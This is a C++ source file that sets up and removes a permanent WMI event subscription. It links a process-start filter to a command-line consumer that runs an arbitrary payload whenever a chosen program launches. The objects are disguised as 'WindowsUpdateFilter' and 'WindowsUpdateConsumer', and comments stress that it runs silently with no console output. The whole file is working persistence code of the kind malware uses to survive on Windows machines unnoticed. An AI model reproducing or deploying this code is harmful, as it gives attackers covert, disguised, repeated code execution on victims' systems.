#include "WmiPersist.h"


// Helper function to insert strings into WMI object properties silently
HRESULT WmiPutString(IWbemClassObject* pObj, LPCWSTR propName, LPCWSTR value) {
    VARIANT var;
    VariantInit(&var);
    var.vt = VT_BSTR;
    var.bstrVal = SysAllocString(value);
    if (!var.bstrVal) return E_OUTOFMEMORY;

    HRESULT hr = pObj->Put(propName, 0, &var, 0);
    VariantClear(&var);
    return hr;
}

// Low-level registration engine - runs completely silently
HRESULT AddWmiSubscription(IWbemServices* pSvc, LPCWSTR filterName, LPCWSTR consumerName, LPCWSTR payloadPath, LPCWSTR triggerProcess, int interval) {
    HRESULT hr;
    IWbemClassObject* pClass = NULL;
    IWbemClassObject* pInst = NULL;

    // Step A: Create the __EventFilter
    hr = pSvc->GetObject(_bstr_t(L"__EventFilter"), 0, NULL, &pClass, NULL);
    if (FAILED(hr)) return hr;
    hr = pClass->SpawnInstance(0, &pInst);
    if (FAILED(hr)) { pClass->Release(); return hr; }

    wchar_t wqlQuery[1024];
    wsprintfW(wqlQuery,
        L"SELECT * FROM __InstanceCreationEvent WITHIN %d "
        L"WHERE (TargetInstance ISA 'Win32_Process' AND TargetInstance.Name = '%s')",
        interval, triggerProcess);

    WmiPutString(pInst, L"Name", filterName);
    WmiPutString(pInst, L"EventNameSpace", L"root\\cimv2");
    WmiPutString(pInst, L"QueryLanguage", L"WQL");
    WmiPutString(pInst, L"Query", wqlQuery);

    hr = pSvc->PutInstance(pInst, WBEM_FLAG_CREATE_OR_UPDATE, NULL, NULL);
    pInst->Release(); pClass->Release();
    if (FAILED(hr)) return hr;

    // Step B: Create the CommandLineEventConsumer
    hr = pSvc->GetObject(_bstr_t(L"CommandLineEventConsumer"), 0, NULL, &pClass, NULL);
    if (FAILED(hr)) return hr;
    hr = pClass->SpawnInstance(0, &pInst);
    if (FAILED(hr)) { pClass->Release(); return hr; }

    WmiPutString(pInst, L"Name", consumerName);
    WmiPutString(pInst, L"CommandLineTemplate", payloadPath);

    hr = pSvc->PutInstance(pInst, WBEM_FLAG_CREATE_OR_UPDATE, NULL, NULL);
    pInst->Release(); pClass->Release();
    if (FAILED(hr)) return hr;

    // Step C: Create the __FilterToConsumerBinding
    hr = pSvc->GetObject(_bstr_t(L"__FilterToConsumerBinding"), 0, NULL, &pClass, NULL);
    if (FAILED(hr)) return hr;
    hr = pClass->SpawnInstance(0, &pInst);
    if (FAILED(hr)) { pClass->Release(); return hr; }

    wchar_t filterRef[512];
    wchar_t consumerRef[512];
    wsprintfW(filterRef, L"__EventFilter.Name=\"%s\"", filterName);
    wsprintfW(consumerRef, L"CommandLineEventConsumer.Name=\"%s\"", consumerName);

    WmiPutString(pInst, L"Filter", filterRef);
    WmiPutString(pInst, L"Consumer", consumerRef);

    hr = pSvc->PutInstance(pInst, WBEM_FLAG_CREATE_OR_UPDATE, NULL, NULL);
    pInst->Release(); pClass->Release();

    return hr;
}


// Low-level cleanup engine - fixed object path formatting
HRESULT RemoveWmiSubscription(IWbemServices* pSvc, LPCWSTR filterName, LPCWSTR consumerName) {
    wchar_t objPath[2048];
    HRESULT hr;

    // FIX: Replaced malformed triple backslashes with clean, standard WMI object reference escaping
    wsprintfW(objPath,
        L"__FilterToConsumerBinding.Filter=\"__EventFilter.Name=\\\"%s\\\"\",Consumer=\"CommandLineEventConsumer.Name=\\\"%s\\\"\"",
        filterName, consumerName);
    pSvc->DeleteInstance(_bstr_t(objPath), 0, NULL, NULL);

    // Step B: Delete the Filter
    wsprintfW(objPath, L"__EventFilter.Name=\"%s\"", filterName);
    pSvc->DeleteInstance(_bstr_t(objPath), 0, NULL, NULL);

    // Step C: Delete the Consumer
    wsprintfW(objPath, L"CommandLineEventConsumer.Name=\"%s\"", consumerName);
    hr = pSvc->DeleteInstance(_bstr_t(objPath), 0, NULL, NULL);

    return hr;
}

HRESULT SetupSubscription(LPCWSTR triggerProcess, LPCWSTR actionProcess, bool install) {
    LPCWSTR fName = L"WindowsUpdateFilter";
    LPCWSTR cName = L"WindowsUpdateConsumer";
    int evaluationIntervalSeconds = 5;

    // 1. Initialize COM library
    HRESULT hr = CoInitializeEx(0, COINIT_MULTITHREADED);
    if (FAILED(hr)) return hr;

    // 2. Set default COM security parameters
    hr = CoInitializeSecurity(
        NULL, -1, NULL, NULL,
        RPC_C_AUTHN_LEVEL_DEFAULT,
        RPC_C_IMP_LEVEL_IDENTIFY,
        NULL, EOAC_NONE, NULL
    );
    if (FAILED(hr) && hr != (HRESULT)0x80010119) {
        CoUninitialize();
        return hr;
    }

    // 3. Obtain WMI locator
    IWbemLocator* pLoc = NULL;
    hr = CoCreateInstance(CLSID_WbemLocator, 0, CLSCTX_INPROC_SERVER, IID_IWbemLocator, (LPVOID*)&pLoc);
    if (FAILED(hr)) {
        CoUninitialize();
        return hr;
    }

    // 4. Connect to ROOT\SUBSCRIPTION
    IWbemServices* pSvc = NULL;
    hr = pLoc->ConnectServer(_bstr_t(L"ROOT\\SUBSCRIPTION"), NULL, NULL, 0, NULL, 0, 0, &pSvc);
    if (FAILED(hr)) {
        pLoc->Release();
        CoUninitialize();
        return hr;
    }

    // 5. Elevate permissions via Proxy Blanket
    hr = CoSetProxyBlanket(
        pSvc, RPC_C_AUTHN_WINNT, RPC_C_AUTHN_NONE, NULL,
        RPC_C_AUTHN_LEVEL_CALL, RPC_C_IMP_LEVEL_IMPERSONATE,
        NULL, EOAC_NONE
    );
    if (FAILED(hr)) {
        pSvc->Release();
        pLoc->Release();
        CoUninitialize();
        return hr;
    }

    // 6. Execute pipeline logic without console outputs
    if (install) {
        RemoveWmiSubscription(pSvc, fName, cName);
        hr = AddWmiSubscription(pSvc, fName, cName, actionProcess, triggerProcess, evaluationIntervalSeconds);
    }
    else {
        hr = RemoveWmiSubscription(pSvc, fName, cName);
    }

    // 7. Teardown handles
    pSvc->Release();
    pLoc->Release();
    CoUninitialize();

    return hr;
}